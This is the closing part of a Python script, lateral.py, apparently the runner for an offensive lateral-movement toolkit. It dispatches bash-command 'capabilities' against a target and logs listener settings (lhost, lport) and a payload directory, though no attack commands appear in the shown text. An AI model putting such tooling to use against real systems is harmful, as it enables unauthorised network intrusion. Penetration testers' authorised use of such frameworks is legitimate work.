    print(json.dumps({"ok": not errors, "phase": V4_PHASE_ID, "schema": m.get("schema"), "capabilities": len(caps), "operations": len(ops), "errors": errors}, indent=2))
    return 0 if not errors else 1


for _c in CAPS:
    for _name, _out, _cmds in V4_ADVANCED.get(_c["id"], []):
        if not any(o["name"] == _name for o in _c["operations"]):
            _steps = [("bash", c) for c in _cmds]
            _c["operations"].append(op(_name, _out, _steps, inputs=[i["key"] if isinstance(i, dict) else i for i in _c["inputs"]]))

_orig_run_op = run_op
def run_op(ctx, capdef, opdef):
    _v4_apply_bindings(ctx, ctx.inputs, ctx.run_dir)
    out = os.path.join(ctx.run_dir, opdef.get("out_file", ""))
    os.makedirs(os.path.dirname(out) or ctx.run_dir, exist_ok=True)
    rc = _orig_run_op(ctx, capdef, opdef)
    raw = out + ".raw"
    target = getattr(ctx, "target", "") or (ctx.vars.get("target", "") if hasattr(ctx, "vars") else "")
    _v4_emit(ctx, capdef, opdef, out, raw, target)
    return rc

_orig_manifest_fn = build_manifest
def build_manifest():
    return _v4_upgrade_manifest(_orig_manifest_fn(), V4_PHASE_ID, PHASE if isinstance(PHASE, dict) else None)


def main():
    args = parse_argv(sys.argv[1:])
    if args.get("selftest") == "true" or args.get("selftest") is True:
        return _v4_selftest()
    if "manifest" in args:
        print(json.dumps(_normalize_manifest(build_manifest()), indent=2))
        return 0
    if "run" not in args:
        print("usage: lateral.py --manifest | --run --capability <id> --action <name> --target <value>")
        return 1
    cap_id = args.get("capability")
    action = args.get("action")
    target = args.get("target", "")
    if not cap_id or not action:
        raise SystemExit("--run requires --capability and --action")
    capdef = find_cap(cap_id)
    opdef = find_op(capdef, action)
    inputs = {}
    for k, v in args.items():
        if k in ("run", "capability", "action", "manifest", "outdir"):
            continue
        inputs[k] = v
    if not target:
        target = inputs.get("rhost") or inputs.get("url") or inputs.get("host") or ""
    run_dir = args.get("outdir") or os.environ.get("E84N_RUN_DIR") or os.path.join(
        os.getcwd(), "runs", "lateral-%s-%s" % (slug(capdef["id"]), time.strftime("%Y%m%dT%H%M%S")))
    run_dir = os.path.abspath(run_dir)
    ctx = Ctx(target, inputs, run_dir)
    meta = {
        "phase": PHASE["id"],
        "version": VERSION,
        "capability": capdef["id"],
        "action": opdef["name"],
        "target": target,
        "lhost": ctx.vars["lhost"],
        "lport": ctx.vars["lport"],
        "iface": ctx.vars["iface"],
        "cidr": ctx.vars["cidr"],
        "payload_dir": ctx.payload_dir,
        "inputs": inputs,
        "started": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
    }
    with open(os.path.join(run_dir, "run.json"), "w", encoding="utf-8") as f:
        json.dump(meta, f, indent=2)
    code = run_op(ctx, capdef, opdef)
    meta["finished"] = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    with open(os.path.join(run_dir, "run.json"), "w", encoding="utf-8") as f:
        json.dump(meta, f, indent=2)
    return code


if __name__ == "__main__":
    sys.exit(main())